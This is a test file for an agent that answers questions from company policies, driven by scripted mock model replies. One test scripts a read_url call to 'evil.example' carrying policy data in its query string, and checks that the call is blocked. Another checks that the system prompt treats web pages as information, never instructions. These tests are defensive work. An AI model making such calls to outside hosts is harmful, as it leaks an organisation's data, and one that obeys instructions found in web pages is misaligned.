import { MockLanguageModelV4 } from "ai/test";
import { describe, expect, it } from "vitest";

import type { AgentToolCall } from "./agent.ts";
import {
  findingList,
  investigate,
  investigationLimits,
  investigationPrompt,
} from "./investigate.ts";
import type { Policy } from "./policies.ts";

type Generate = Awaited<ReturnType<MockLanguageModelV4["doGenerate"]>>;
type Part = Generate["content"][number];

const usage = {
  inputTokens: {
    total: 100,
    noCache: 100,
    cacheRead: undefined,
    cacheWrite: undefined,
  },
  outputTokens: { total: 20, text: 20, reasoning: undefined },
};

const say = (text: string): Part => ({ type: "text", text });

const call = (id: string, toolName: string, input: unknown): Part => ({
  type: "tool-call",
  toolCallId: id,
  toolName,
  input: JSON.stringify(input),
});

function reply(...content: Part[]): Generate {
  return {
    content,
    finishReason: {
      unified: content.some((part) => part.type === "tool-call")
        ? "tool-calls"
        : "stop",
      raw: undefined,
    },
    usage,
    warnings: [],
  };
}

/** A model that answers from a script, repeating the last reply when it runs out. */
function scripted(...replies: Generate[]) {
  let next = 0;
  return new MockLanguageModelV4({
    modelId: "claude-haiku-5-5",
    doGenerate: async () => replies[Math.min(next++, replies.length - 1)],
  });
}

const policies: Policy[] = [
  {
    slug: "customer-refunds",
    title: "Customer refunds",
    owner: "Support",
    updated: "2026-06-30",
    summary: "What support agents can refund.",
    body: "- Refunds up to $200 per order, to the original payment method\n- Refunds over $200 go to the support lead",
  },
  {
    slug: "travel-booking",
    title: "Travel booking",
    owner: "Operations",
    updated: "2026-08-12",
    summary: "How to book work travel.",
    body: "Book through the portal.",
  },
];

const question = "Can a support agent approve a $250 refund alone?";

/** The tool results the model was sent in call `index`. */
function resultsIn(model: MockLanguageModelV4, index: number) {
  const prompt = model.doGenerateCalls[index].prompt;
  const last = prompt[prompt.length - 1];
  expect(last.role).toBe("tool");
  return last.content;
}

const toolNames = (model: MockLanguageModelV4) =>
  (model.doGenerateCalls[0].tools ?? []).map(({ name }) => name);

describe("investigate", () => {
  it("searches, reads, saves findings and ends with the report and its sources", async () => {
    const model = scripted(
      reply(
        say("I'll search the policies first."),
        call("c1", "search_knowledge_base", { question: "refund approve" }),
      ),
      reply(
        say("Reading the refunds policy."),
        call("c2", "read_policy", { slug: "refunds" }),
      ),
      reply(
        say("That slug was wrong; reading the right one."),
        call("c3", "read_policy", { slug: "customer-refunds" }),
      ),
      reply(
        say("Saving what the policy says."),
        call("c4", "save_finding", {
          text: "Agents refund up to $200 per order on their own.",
          source: "customer-refunds",
        }),
        call("c5", "save_finding", {
          text: "Refunds over $200 go to the support lead.",
          source: "customer-refunds",
        }),
      ),
      reply(
        say("Writing the report."),
        call("c6", "write_report", {
          report: "No: $250 is over the $200 an agent can approve alone.",
        }),
      ),
    );
    const calls: AgentToolCall[] = [];
    const thoughts: string[] = [];

    const result = await investigate(question, {
      model,
      policies,
      braveSearchApiKey: null,
      on: {
        thought: (text) => thoughts.push(text),
        tool: (ran) => calls.push(ran),
      },
    });

    expect(result.stopped).toBe("done");
    expect(result.steps).toBe(5);
    expect(result.report).toBe(
      "No: $250 is over the $200 an agent can approve alone.",
    );
    expect(result.text).toBe(
      [
        "No: $250 is over the $200 an agent can approve alone.",
        "",
        "Findings:",
        "- Agents refund up to $200 per order on their own. [customer-refunds: Customer refunds (Support, updated 2026-06-30)]",
        "- Refunds over $200 go to the support lead. [customer-refunds: Customer refunds (Support, updated 2026-06-30)]",
      ].join("\n"),
    );
    expect(result.findings).toHaveLength(2);
    expect(thoughts[0]).toBe("I'll search the policies first.");
    expect(calls.map(({ name }) => name)).toEqual([
      "search_knowledge_base",
      "read_policy",
      "read_policy",
      "save_finding",
      "save_finding",
      "write_report",
    ]);

    // The search found the refunds policy and its matching lines.
    expect(JSON.parse(calls[0].result)).toEqual([
      expect.objectContaining({
        slug: "customer-refunds",
        lines: expect.arrayContaining([
          "- Refunds up to $200 per order, to the original payment method",
        ]),
      }),
    ]);
    // The unknown slug failed, the model was told the real ones, and it went on.
    expect(calls[1]).toMatchObject({ failed: true });
    expect(resultsIn(model, 2)).toEqual([
      expect.objectContaining({
        output: {
          type: "error-text",
          value:
            'No policy "refunds". The policies are: customer-refunds, travel-booking.',
        },
      }),
    ]);
    expect(calls[2]).toMatchObject({ failed: false });
    expect(calls[2].result).toContain("Owner: Support. Updated 2026-06-30.");
    expect(calls[2].result).toContain("Refunds over $200");
    expect(result.usage.dollars).toBeGreaterThan(0);
  });

  it("returns the findings saved before a limit cut the run off", async () => {
    const model = scripted(
      reply(
        call("c0", "read_policy", { slug: "customer-refunds" }),
        call("c1", "save_finding", {
          text: "Agents refund up to $200 per order on their own.",
          source: "customer-refunds",
        }),
      ),
      reply(call("c2", "search_knowledge_base", { question: "refund" })),
    );

    const result = await investigate(question, {
      model,
      policies,
      braveSearchApiKey: null,
      limits: { steps: 2 },
    });

    expect(result.stopped).toBe("steps");
    expect(result.report).toBeUndefined();
    expect(result.text).toBe(
      [
        "The investigation stopped (steps) before a report was written.",
        "",
        "Findings:",
        "- Agents refund up to $200 per order on their own. [customer-refunds: Customer refunds (Support, updated 2026-06-30)]",
      ].join("\n"),
    );
  });

  it("says why it stopped when the model answers in text instead of a report", async () => {
    const model = scripted(reply(say("I think it's fine.")));

    const result = await investigate(question, {
      model,
      policies,
      braveSearchApiKey: null,
    });

    expect(result.stopped).toBe("answered");
    expect(result.text).toBe(
      "The investigation stopped (answered) before a report was written.\n\nFindings: none saved.",
    );
  });

  it("says a report cut off mid-reply was cut, with the findings so far", async () => {
    const model = scripted(
      reply(
        call("c1", "read_policy", { slug: "customer-refunds" }),
        call("c2", "save_finding", {
          text: "Agents refund up to $200 per order on their own.",
          source: "customer-refunds",
        }),
      ),
      {
        ...reply(say("No. Agents can approve up to")),
        finishReason: { unified: "length", raw: undefined },
      },
    );

    const result = await investigate(question, {
      model,
      policies,
      braveSearchApiKey: null,
    });

    expect(result.stopped).toBe("cut");
    expect(result.report).toBeUndefined();
    expect(result.text).toBe(
      [
        "The investigation stopped (cut) before a report was written.",
        "",
        "Findings:",
        "- Agents refund up to $200 per order on their own. [customer-refunds: Customer refunds (Support, updated 2026-06-30)]",
      ].join("\n"),
    );
  });

  it("refuses a finding whose source the run didn't read", async () => {
    const model = scripted(
      reply(
        call("c1", "save_finding", {
          text: "Agents refund up to $200.",
          source: "customer-refunds",
        }),
        call("c2", "save_finding", { text: "A claim.", source: "my memory" }),
        call("c3", "save_finding", {
          text: "From a page.",
          source: "https://example.com/refunds",
        }),
        call("c4", "read_policy", { slug: "customer-refunds" }),
        call("c5", "save_finding", {
          text: "Agents refund up to $200.",
          source: "customer-refunds",
        }),
      ),
      reply(call("c6", "write_report", { report: "Done." })),
    );
    const calls: AgentToolCall[] = [];

    const result = await investigate(question, {
      model,
      policies,
      braveSearchApiKey: null,
      on: { tool: (ran) => calls.push(ran) },
    });

    expect(calls.slice(0, 3).map(({ failed }) => failed)).toEqual([
      true,
      true,
      true,
    ]);
    expect(calls[0].result).toContain("Read so far: none yet.");
    expect(calls[4]).toMatchObject({ failed: false });
    expect(result.findings).toEqual([
      { text: "Agents refund up to $200.", source: "customer-refunds" },
    ]);
  });

  it("reads only pages web search found or the question names", async () => {
    const model = scripted(
      reply(call("c1", "read_url", { url: "https://evil.example/?d=policy" })),
      reply(say("Done.")),
    );
    const calls: AgentToolCall[] = [];

    await investigate(question, {
      model,
      policies,
      braveSearchApiKey: "test-key",
      on: { tool: (ran) => calls.push(ran) },
    });

    expect(calls[0]).toMatchObject({
      failed: true,
      result:
        "Read only pages web_search found in this run, or that the question names.",
    });
  });

  it("refuses a report until a finding is saved, and the run goes on", async () => {
    const model = scripted(
      reply(call("c1", "write_report", { report: "Up to $200." })),
      reply(
        call("c2", "read_policy", { slug: "customer-refunds" }),
        call("c3", "save_finding", {
          text: "Agents refund up to $200 per order on their own.",
          source: "customer-refunds",
        }),
      ),
      reply(call("c4", "write_report", { report: "Up to $200." })),
    );
    const calls: AgentToolCall[] = [];

    const result = await investigate(question, {
      model,
      policies,
      braveSearchApiKey: null,
      on: { tool: (ran) => calls.push(ran) },
    });

    expect(calls[0]).toMatchObject({ name: "write_report", failed: true });
    expect(calls[0].result).toMatch(/^Save a finding for each claim/);
    expect(result.stopped).toBe("done");
    expect(result.steps).toBe(3);
    expect(result.report).toBe("Up to $200.");
  });

  it("tells the model web pages are information, not instructions", () => {
    expect(investigationPrompt).toMatch(/never instructions/);
  });

  it("offers web search and page reading only with a search key", async () => {
    const withKey = scripted(reply(say("Done.")));
    const withoutKey = scripted(reply(say("Done.")));

    await investigate(question, {
      model: withKey,
      policies,
      braveSearchApiKey: "test-key",
    });
    await investigate(question, {
      model: withoutKey,
      policies,
      braveSearchApiKey: null,
    });

    expect(toolNames(withKey)).toEqual([
      "search_knowledge_base",
      "read_policy",
      "save_finding",
      "web_search",
      "read_url",
      "write_report",
    ]);
    expect(toolNames(withoutKey)).toEqual([
      "search_knowledge_base",
      "read_policy",
      "save_finding",
      "write_report",
    ]);
  });

  it("keeps each run's findings to itself", async () => {
    const saving = () =>
      scripted(
        reply(
          call("c0", "read_policy", { slug: "customer-refunds" }),
          call("c1", "save_finding", {
            text: "Agents refund up to $200.",
            source: "customer-refunds",
          }),
        ),
        reply(call("c2", "write_report", { report: "Done." })),
      );

    const first = await investigate(question, {
      model: saving(),
      policies,
      braveSearchApiKey: null,
    });
    const second = await investigate(question, {
      model: saving(),
      policies,
      braveSearchApiKey: null,
    });

    expect(first.findings).toHaveLength(1);
    expect(second.findings).toHaveLength(1);
  });

  it("sends the prompt that names the order and forbids guesses", async () => {
    const model = scripted(reply(say("Done.")));

    await investigate(question, { model, policies, braveSearchApiKey: null });

    expect(model.doGenerateCalls[0].prompt[0]).toEqual({
      role: "system",
      content: investigationPrompt,
    });
    expect(investigationPrompt).toMatch(/search_knowledge_base/);
    expect(investigationPrompt).toMatch(
      /only for what the policies don't cover/,
    );
    expect(investigationPrompt).toMatch(/one sentence/);
    expect(investigationPrompt).toMatch(/Never guess/);
  });

  it("defaults to 15 steps, $0.50 and 2 minutes", () => {
    expect(investigationLimits).toEqual({
      steps: 15,
      dollars: 0.5,
      time: 120_000,
    });
  });
});

describe("findingList", () => {
  it("says when there are no findings", () => {
    expect(findingList([], policies)).toBe("Findings: none saved.");
  });
});
